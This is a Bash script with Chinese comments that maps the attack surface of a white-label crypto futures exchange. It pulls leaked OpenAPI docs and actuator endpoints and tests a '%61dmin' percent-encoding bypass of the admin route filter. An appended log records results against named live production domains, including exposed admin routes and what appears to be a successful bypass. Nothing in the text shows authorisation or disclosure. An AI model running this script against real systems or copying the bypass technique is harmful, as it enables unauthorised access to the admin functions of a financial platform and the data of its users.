#!/usr/bin/env bash
# 白标合约/现货平台 springdoc 未授权文档泄露 + 后台接口面测绘
# 用法: bash springdoc_admin_surface_probe.sh https://TARGET /futures/fapi/market
set -u
BASE="${1:?TARGET, e.g. https://TARGET}"
PFX="${2:-/futures/fapi/market}"
UUID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null || python3 -c 'import uuid;print(uuid.uuid4())')
HDR=(-H "platform: web" -H "version: 1.0.0" -H "lang: en" -H "tenantId: 4" -H "asi-uuid: ${UUID}")

echo "== [0] 同构建多前端域识别（/pro/p/app/conf 指纹） =="
# 对每个候选域: curl -sk https://$D/pro/p/app/conf | sha256sum
# sha256 相同 => 同一构建；再拉 api-docs 比对路径集（通常只有 servers[0].url 不同）

echo "== [1] 多前缀探 api-docs / swagger-ui / actuator =="
for pfx in "$PFX" /futures/fapi/market /futures/dapi/market /api /; do
  for p in /v3/api-docs /v3/api-docs/swagger-config /swagger-ui/index.html /actuator/health; do
    curl -sk -o /dev/null -w "%{http_code} %{size_download}B  ${pfx}${p}\n" "${BASE}${pfx}${p}"
  done
done

echo "== [2] 拉全文，按 path 前缀 + tags 双口径统计 admin 接口 =="
curl -sk "${HDR[@]}" "${BASE}${PFX}/v3/api-docs" -o api-docs.json
python3 - api-docs.json <<'PY'
import json, sys, os, collections
d = json.load(open(sys.argv[1]))
paths = d.get('paths', {})
print('openapi:', d.get('openapi'), '| paths:', len(paths), '| bytes:', os.path.getsize(sys.argv[1]))
tags = collections.Counter()
admin_path, admin_tag = [], []
for p, v in paths.items():
    if '/admin/' in p:
        admin_path.append(p)
    for m, op in v.items():
        if m.startswith('x-') or m == 'parameters':
            continue
        for t in op.get('tags', []):
            tags[t] += 1
        if 'admin' in ' '.join(op.get('tags', [])):
            admin_tag.append(f'{m.upper():6s} {p}')
print('== tags ==')
for t, c in tags.most_common():
    print(f'  {c:4d} {t}')
print(f'== 路径前缀 /admin/ : {len(admin_path)} 条 ==')
print(f'== tags 含 admin   : {len(admin_tag)} 条 ==')
print('\n'.join(admin_tag))

# 与另一台同构建主机比对路径集
# python3 -c "import json;a=json.load(open('a.json'))['paths'];b=json.load(open('b.json'))['paths'];print('diff',set(a)^set(b))"
PY

echo "== [3] /admin 前缀门判定：真实路由 / 伪造 admin 路由 / 非 admin 伪造路由 =="
for u in "/admin/banner/pages" "/admin/qzv9x_nonexist" "/qzv9x_nonexist"; do
  printf '%-28s -> ' "$u"
  curl -sk -w ' [%{http_code} %{size_download}B]\n' "${BASE}${PFX}${u}"
done

echo "== [3b] 单字符百分号编码绕过前缀过滤（%61dmin） =="
for u in "/%61dmin/banner/list" "/%61dmin/balance/bill/getInternalTransferRecordList"; do
  printf '%-64s -> ' "$u"
  curl -sk --path-as-is -w ' [%{http_code} %{size_download}B]\n' "${BASE}${PFX}${u}"
done
# 判据：55B {"code":-1,"msg":"ILLEGAL_REQUEST"}=过滤器生效；
#       52B {"code":-1,"msg":"invalid_transferType"}=已绕过并命中 handler；405=进入 MVC

echo "== [4] 阴性对照：同主机已知需鉴权接口 + 主站 SPA 根 api-docs =="
curl -sk -o /dev/null -w '/uc/u/user/infos -> %{http_code} %{size_download}B\n' "${BASE}/uc/u/user/infos"
curl -sk -o /dev/null -w '/v3/api-docs (SPA 根) -> %{http_code} %{size_download}B\n' "${BASE}/v3/api-docs"

# 判据：
#  - 两条 /admin/* 返回同长度 CommonResponse(code=-1,msg=ILLEGAL_REQUEST) 且非 admin 伪造路由 404
#      => /admin/ 被前缀级统一过滤器拦截，但 %61dmin 单字符编码即可绕过
#  - 只有伪造 admin 路由 404 而真路由正常响应 => 可直接尝试后台接口
#  - [4] 必须 403/401 且 body 极小；若 200 带业务 JSON，说明鉴权整体缺失，结论改写
#  - 主站根 /v3/api-docs 返回 HTML（非 JSON）=> 文档来自 market 微服务而非 SPA 兜底

# ─────────────────────────────────────────────────────────────
# 2026-11-01 追加：品牌级多入口实测记录（同一白标后端）
# ─────────────────────────────────────────────────────────────
# 入口 A: https://www.mgdevlab.com （MGBX devlab 前端，tenantId=4，与 dev aeget.linkdevnetwork.com 同后端）
#   GET /futures/fapi/market/v3/api-docs      -> 200 / 338189B / openapi=3.0.3 / paths=211 / 158 条 /admin/
#   GET /futures/fapi/market/actuator/health  -> 200 / 49B {"status":"UP","groups":["liveness","readiness"]}
#   GET /futures/fapi/market/actuator/prometheus -> 可读（内网拓扑/URI 清单/异常标签）
#   GET /futures/fapi/market/admin/banner/list -> 200 / 55B {"code":-1,"msg":"ILLEGAL_REQUEST","data":null}
#   GET /futures/fapi/market/%61dmin/balance/bill/getInternalTransferRecordList
#                                             -> 200 / 52B {"code":-1,"msg":"invalid_transferType","data":null}
#   GET /futures/fapi/market/%61dmin/banner/list -> 405 Method Not Allowed（进入 MVC）
#
# 入口 B: https://www.mgbx.com （生产）
#   GET /futures/fapi/market/v3/api-docs      -> 200 / 329252B / paths=205（含同量 admin 路由）
#
# 入口 C/D（此前实测同构建）: https://megabit.vip（205 条 / 329251B）
#                            https://www.mg250.net（205 条 / 329253B / 158 条 /admin/）
#   两份文档路径集零差集，仅 servers[0].url 不同。
#
# 对照：主站 SPA 根 GET /v3/api-docs -> 200 / 7299B HTML（非 JSON）
#
# 结论：文档泄露是品牌级问题——同一后端的所有前端域都可匿名拉全量 OpenAPI，
#       泄露的后台路由表可直接当 %61dmin 编码绕过的打点字典。
#       本轮未取到业务数据，定级 medium。
#
# 产物：/opt/artex/data/tasks/1/i1170/{dev_market_api-docs.json,prod_market_api-docs.json,admin_scan_results.json,admin_scan.log}